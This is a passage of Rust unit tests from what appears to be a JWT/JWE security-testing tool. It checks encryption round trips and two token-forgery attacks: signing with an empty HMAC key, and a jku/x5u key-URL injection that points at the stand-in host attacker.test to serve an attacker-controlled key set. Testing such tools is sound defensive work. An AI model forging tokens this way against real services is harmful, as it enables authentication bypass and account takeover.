        assert!(found[1].jwe.is_none());
        let jwe = at.jwe.as_ref().unwrap();
        assert_eq!(
            jwe_header_text(jwe),
            "{\n  \"alg\": \"A128KW\",\n  \"enc\": \"A128CBC-HS256\"\n}"
        );
        let plain = decrypt(jwe, With::Secret(&key)).unwrap();
        assert_eq!(String::from_utf8(plain).unwrap(), plaintext);
        assert!(decrypt(jwe, With::Secret(&[0; 16])).is_err());

        // Edited plaintext under the old header, written where the old token was.
        let new = encrypt(&jwe_header_text(jwe), b"Live longer.", With::Secret(&key)).unwrap();
        let written = replace(message.as_bytes(), at, &new);
        let again = find(&written);
        assert_eq!(again.len(), 2);
        assert_eq!(
            again[0].jwt.header_b64, at.jwt.header_b64,
            "the header's bytes are kept"
        );
        let back = decrypt(again[0].jwe.as_ref().unwrap(), With::Secret(&key)).unwrap();
        assert_eq!(back, b"Live longer.");
        assert_eq!(Found::alone(&new).unwrap().jwe.unwrap().raw, new);
        assert!(Found::alone("not.a.token").is_none());
    }

    #[test]
    fn a_signed_token_is_wrapped_as_a_nested_token() {
        let key = parse_key(EC_JWK).unwrap();
        let header = jwe_header(None, "ECDH-ES+A128KW", "A128GCM", true);
        assert_eq!(
            compact(&header).unwrap(),
            r#"{"alg":"ECDH-ES+A128KW","enc":"A128GCM","cty":"JWT"}"#
        );
        let token = encrypt(&header, ALICE.as_bytes(), With::Key(&key)).unwrap();
        let jwe = Jwe::parse(&token).unwrap();
        assert_eq!(decrypt(&jwe, With::Key(&key)).unwrap(), ALICE.as_bytes());
        // An old header keeps its other members and their order.
        let old = r#"{"kid":"k1","alg":"dir","enc":"A128GCM"}"#;
        assert_eq!(
            compact(&jwe_header(Some(old), "A256KW", "A256GCM", false)).unwrap(),
            r#"{"kid":"k1","alg":"A256KW","enc":"A256GCM"}"#
        );
    }

    #[test]
    fn the_empty_key_and_key_url_attacks_make_their_tokens() {
        let t = alice();
        let key = parse_key(EC_JWK).unwrap();
        let empty = attack(&t, Attack::EmptyKey).unwrap();
        let algs: Vec<String> = empty
            .iter()
            .map(|f| Jwt::parse(&f.token).unwrap().alg())
            .collect();
        assert_eq!(algs, ["HS256", "HS384", "HS512"]);
        for f in &empty {
            let forged = Jwt::parse(&f.token).unwrap();
            assert!(verify_secret(&forged, b"").unwrap());
            assert_eq!(forged.payload_b64, t.payload_b64);
        }

        let url = "https://attacker.test/jwks.json";
        let made = attack(
            &t,
            Attack::KeyUrl {
                header: "jku",
                url,
                key: Some(&key),
            },
        )
        .unwrap();
        let forged = Jwt::parse(&made[0].token).unwrap();
        assert_eq!(forged.header["jku"], url);
        assert_eq!(forged.alg(), "ES256");
        assert!(verify_key(&forged, &key).unwrap());
        // The key set to serve holds the public half under the token's kid.
        let set: serde_json::Value =
            serde_json::from_str(made[0].serve.as_deref().unwrap()).unwrap();
        assert_eq!(set["keys"][0]["kid"], forged.header["kid"]);
        assert_eq!(set["keys"][0]["x"], key.public_jwk()["x"]);
        assert!(set["keys"][0].get("d").is_none());

        // Without a key the signature stays: the question is only whether
        // the server fetches the URL.
        let ping = attack(
            &t,
            Attack::KeyUrl {
                header: "x5u",
                url,
                key: None,
            },
        )
        .unwrap();
        let kept = Jwt::parse(&ping[0].token).unwrap();
        assert_eq!(kept.header["x5u"], url);
        assert_eq!(kept.signature_b64, t.signature_b64);
        assert!(ping[0].serve.is_none());
        assert!(matches!(
            attack(
                &t,
                Attack::KeyUrl {
                    header: "kid",
                    url,
                    key: None
                }
            ),
            Err(JwtError::NotAKeyUrl(_))
        ));
    }
}
